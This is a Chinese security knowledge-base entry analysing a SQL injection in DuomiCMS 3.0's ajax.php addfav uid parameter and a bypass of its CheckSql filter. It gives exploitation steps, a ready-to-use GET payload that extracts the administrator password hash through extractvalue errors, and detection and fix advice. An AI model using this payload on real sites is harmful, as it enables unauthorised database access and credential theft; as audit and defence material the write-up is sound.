---
id: web-generic-sqli-duomicms-ajax-addfav-uid-checksql-clean-bypass
title: DuomiCMS 3.0 前台 ajax.php addfav 的 uid SQL 注入：GPC 变量注册使 uid 无引号拼接；CheckSql 把成对单引号间内容掩成 $s$ 检测却返回原 $db_string，子查询夹在两个 \' 间即绕过；addslashes 转义引号用反引号包成 `\'`.``.vid 保持语法，配 extractvalue 报错注入读管理员哈希
type: scenario
domain: web
path: web/generic/sqli
technique: duomicms-ajax-addfav-uid-checksql-quote-mask-bypass
tags:
- php
- duomicms
- cms
- sqli
- error-based
- waf-bypass
- code-audit
- check-bypass
- addslashes
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: DuomiCMS 3.0（CNVD-2018-05568 通告：DuomiCms x3.0 前台 duomiphp/ajax.php 存在 SQL 注入）
verification:
  verified_by: verifier-V1425
  verified_at: '2026-12-20T12:58:33+08:00'
  notes: 已对照原文及 26 张图片核对：ajax.php addfav 的 uid 无引号拼接、common.php GPC 变量注册、CheckSql 掩码 $clean 检测却 return $db_string、反引号包转义引号的 addslashes 绕过、extractvalue 回显 duomi_admin.password 片段均与原文截图一致；affected_versions 取自原文引用的 CNVD-2018-05568 通告 DuomiCms x3.0 表述；PoC 未在本机执行
url: /docs/web/generic/sqli/web-generic-sqli-duomicms-ajax-addfav-uid-checksql-clean-bypass/
draft: false
kb_aliases:
- DuomiCMS 前台 SQL 注入
- CNVD-2018-05568
- addfav uid 注入
- CheckSql 引号掩码绕过
- $clean 检测 $db_string 执行不一致
- addslashes 反引号包裹转义引号
- extractvalue 报错注入读 duomi_admin
---

## 一句话结论

DuomiCMS 3.0 前台 `duomiphp/ajax.php?action=addfav` 的 `$uid` 来自 `common.php` 对 GPC 的 `$$k` 变量注册、且无引号拼在 `Select id From duomi_favorite where vid=$id and uid=$uid` 末尾（`$id` 有 `is_numeric`，`$score` 位于中段需注释被拦）。绕过分两层：① `sql.class.php` 的 `CheckSql` 先把两条单引号之间的内容替换成 `$s$` 生成 `$clean` 做黑名单/注释/函数检测，最后却 `return $db_string`（原串）——把 `extractvalue((select ...))` 整段夹在两条单引号之间，`$clean` 里只剩 `$s$` 通过检查，实际执行的仍是原串；② `_RunMagicQuotes` 的 `addslashes` 把 `'` 变成 `\'`，用反引号把 `\'` 包成标识符并接 `.``.vid`（`` `\'`.``.vid ``）保持 SQL 语法，最终 `extractvalue(1,concat_ws(0x3A,0x3A,(select`password` from`duomi_admin` limit 1)))` 报错回显管理员口令哈希。

## 原理

- **注入点**：`duomiphp/ajax.php` 顶部 `require_once('common.php')`、`$action=trim($action)`、`$id = (isset($id) && is_numeric($id)) ? $id : 0;`；`addfav()`：
  ```php
  global $id,$uid,$dsql;
  if(intval($uid) < 1) return "err";
  $row = $dsql->GetOne("Select id From `duomi_favorite` where vid=$id and uid=$uid ");
  if(!is_array($row)){ $dsql->ExecuteNoneQuery("insert into `duomi_favorite` values('','$uid','$id','".time()."')"); }
  return "ok";
  ```
  `$uid` 未加引号、位于 SQL 末尾（后面只有 GetOne 追加的 `limit 0,1;`），最易利用。
- **$uid 为什么可控**：`duomiphp/common.php` 的变量注册 `foreach(Array('_GET','_POST','_COOKIE') as $request){ foreach($$request as $k=>$v){ $$k = _RunMagicQuotes($v); } }` —— 任意请求参数名都会变成同名全局变量；`_RunMagicQuotes` 在 `!get_magic_quotes_gpc()` 时执行 `addslashes($v)`。
- **第一层防线**：`webscan.php` 的 `$getfilter/$postfilter/$cookiefilter` 正则先过滤 GPC（拦 union/sleep/benchmark/load_file/outfile/alert、`select ... from` 形式等在特定字符条件下的组合）。原文 payload 不含这些被拦组合（用 `extractvalue` 报错注入，`select`后紧跟反引号），实测“完美绕过 $getfilter”。
- **第二层防线（CheckSql）**：`GetOne()` → `Execute("one")` → `safeCheck` 时调 `CheckSql($this->queryString)`：
  - 对 select 先跑 `$notallow1 = "[^0-9a-z@\._\-]{1,}(union|sleep|benchmark|load_file|outfile)[^0-9a-z@\._\-]{1,}"`（对 `$db_string`）；
  - 然后 `while(true)` 扫描单引号：找到下一个 `'` 把其前内容拼进 `$clean`，再用内层循环跳过 `\'` 转义引号，处理后 `$clean .= '$s$'; $old_pos = $pos + 1;` —— **把一对单引号之间的内容整体掩成 `$s$`**；
  - 之后对 `$clean` 检测 union、`/*`、`--`、`#`、`sleep(`、`benchmark(`、`load_file(`、`outfile`、`(select ... from` 子查询等；
  - **关键缺陷**：检测用的是 `$clean`，函数最后却 `return $db_string;`（未被掩码的原句）→ 检查对象与执行对象不一致。
- **addslashes 绕过**：`$uid` 里的 `'` 经 `_RunMagicQuotes` 变成 `\'`；payload 把该转义引号用反引号包起来（`` `\'` ``）再接 `` .``.vid ``（原文实测 MySQL 5.5.53 下语法成立），并把危险表达式夹在这样两条引号之间：
  - `uid=10101 and `'`.``.vid and extractvalue(1,concat_ws(0x3A,0x3A,(select`password` from`duomi_admin` limit 1))) and `'`.``.vid`
  - CheckSql 掩码后 `$clean` 为 `select id from \`duomi_favorite\` where vid=1 and uid=10101 and \`\$s$\`.``.vid` —— 子查询被 `$s$` 吃掉，检测全过；
  - 执行时用原 `$db_string`：`` `\'`.``.vid ... `\'`.``.vid `` 让被转义的引号以反引号标识符形式合法嵌入，`extractvalue` 触发 `XPATH syntax error: ':f297a57a5a743894a0e4'`，回显 `duomi_admin.password` 的哈希片段。
- **为什么成立**：典型的 check-vs-use 脱节 —— “用于检测的字符串”可被攻击者用引号边界操纵成只看安全片段，而真正执行的仍是原始 SQL；叠加 addslashes 只转义引号、不改变反引号可作合法标识符的事实。

## 触发条件

- DuomiCMS 3.0（CNVD-2018-05568 通告；原文实测 MySQL 5.5.53）前台 `duomiphp/ajax.php` 可访问，`action=addfav`。
- `common.php` 的 GPC `$$k` 变量注册生效（`$uid` 可为请求参数）；`$uid` 无引号拼接、位于语句末尾。
- 数据库错误信息会回显到页面（`duomichs Error Warning! ... Error infos`）——报错注入前提；否则需换盲注（注意 sleep/benchmark 被过滤）。
- `webscan.php` 与 `CheckSql` 两个过滤在目标版本中生效（本文正是绕它们）。

## 利用步骤

1. 读 `common.php`（GPC 变量注册、`_RunMagicQuotes`）、`ajax.php`（`addfav` 的 SQL 拼接）与 `sql.class.php`（`CheckSql` 掩码逻辑与 `return $db_string`），确认 `$uid` 注入点。
2. 先打无子查询的验证 payload：`ajax.php?action=addfav&id=1&uid=1 and extractvalue(1,concat_ws(0x3A,0x3A,version()))` → 页面报错 `XPATH syntax error: ':5.5.53'`（确认注入与报错回显；此串不含 select/union 等，直接过 CheckSql）。
3. 构造带子查询的 payload：把 `and extractvalue(...(select ...) limit 1))` 夹在两条单引号之间（供 CheckSql 掩码吞掉），两条引号各用反引号包裹并接 `.``.vid` 以抵消 addslashes 并使语法合法：
   ```text
   /duomiphp/ajax.php?action=addfav&id=1&uid=10101 and `'`.``.vid and extractvalue(1,concat_ws(0x3A,0x3A,(select`password` from`duomi_admin` limit 1))) and `'`.``.vid
   ```
4. 发请求（URL 编码空格为 %20）；页面回显 `Error infos: XPATH syntax error: ':f297a57a5a743894a0e4'`，即 `duomi_admin.password` 读出（extractvalue 单次最多约 32 字符，可配合 substring/偏移或换 updatexml 取全文）。
5. 原文提到其余候选：`$id` 有 `is_numeric` 只能走 16 进制二次注入（insert 被单引号包裹无法利用）；`$score` 位于 SQL 中段需注释符，被 `CheckSql` 的 comment detect（`/*`、`--`、`#`）拦截，不好利用。

## PoC

```http
GET /duomiphp/ajax.php?action=addfav&id=1&uid=10101%20and%20`'`.``.vid%20and%20extractvalue(1,concat_ws(0x3A,0x3A,(select`password`%20from`duomi_admin`%20limit%201)))%20and%20`'`.``.vid HTTP/1.1
Host: target
```

```text
# 经过 common.php 的 _RunMagicQuotes 后（' → \'）：
Select id From `duomi_favorite` where vid=1 and uid=10101 and `\'`.``.vid and extractvalue(1,concat_ws(0x3A,0x3A,(select`password` from`duomi_admin` limit 1))) and `\'`.``.vid limit 0,1;

# CheckSql 掩码后的 $clean（检测对象）：
select id from `duomi_favorite` where vid=1 and uid=10101 and `\$s$`.``.vid

# 页面回显：
# Error infos: XPATH syntax error: ':f297a57a5a743894a0e4'
```

说明：原文给出完整 URL、Burp/HackBar 请求与报错回显截图；PoC 为结构化复现，未在本机执行。

## 变体与关联

- 变体：同一函数里 `$score` 需注释截断被 comment detect 拦、`$id` 被 `is_numeric` 拦——同一入口内不同参数的利用难度取决于过滤位置。
- 变体（addslashes 的其他绕法）：GBK 宽字节（[[web-generic-sqli-gbk-wide-byte-escape-bypass]]）、`stripslashes` 抵消（[[web-generic-sqli-stripslashes-cancel-addslashes]]）、截断吞反斜杠（[[web-generic-sqli-addslashes-then-substr-truncation-quote-breakout]]）。
- 关联：[[web-generic-auth-duomicms-variable-override-session-forge]]（同 CMS `common.php` 变量注册导致的会话伪造）、[[web-php-rce-duomicms-searchword-parseif-iflabel-eval]]（同 CMS 前台 RCE）。
- 边界：`magic_quotes_gpc` 已开仍会产生 `\'`（payload 同样适用）；若 `display_errors` 关闭无法报错注入需改盲注；若 CheckSql 改为返回/校验 `$clean` 或参数化则失效。

## 检测与防御

- 检测：URL/参数中出现 `extractvalue`、`updatexml`、`concat_ws`、`0x3A`、反引号包反斜杠引号（`` `\'` ``）、`.``.vid` 等特征；`action=addfav` 请求携带空格+and；数据库 XPATH syntax error 回显。
- 防御：`$uid` 强制 `intval`/参数化查询（PDO 预处理）；不要在 `common.php` 里遍历 GPC 生成全局变量（`$$k` 注册）；`CheckSql` 应校验实际执行的 `$db_string` 并白名单，而不是掩码后只看 `$clean`；关闭页面错误回显；升级/打补丁。
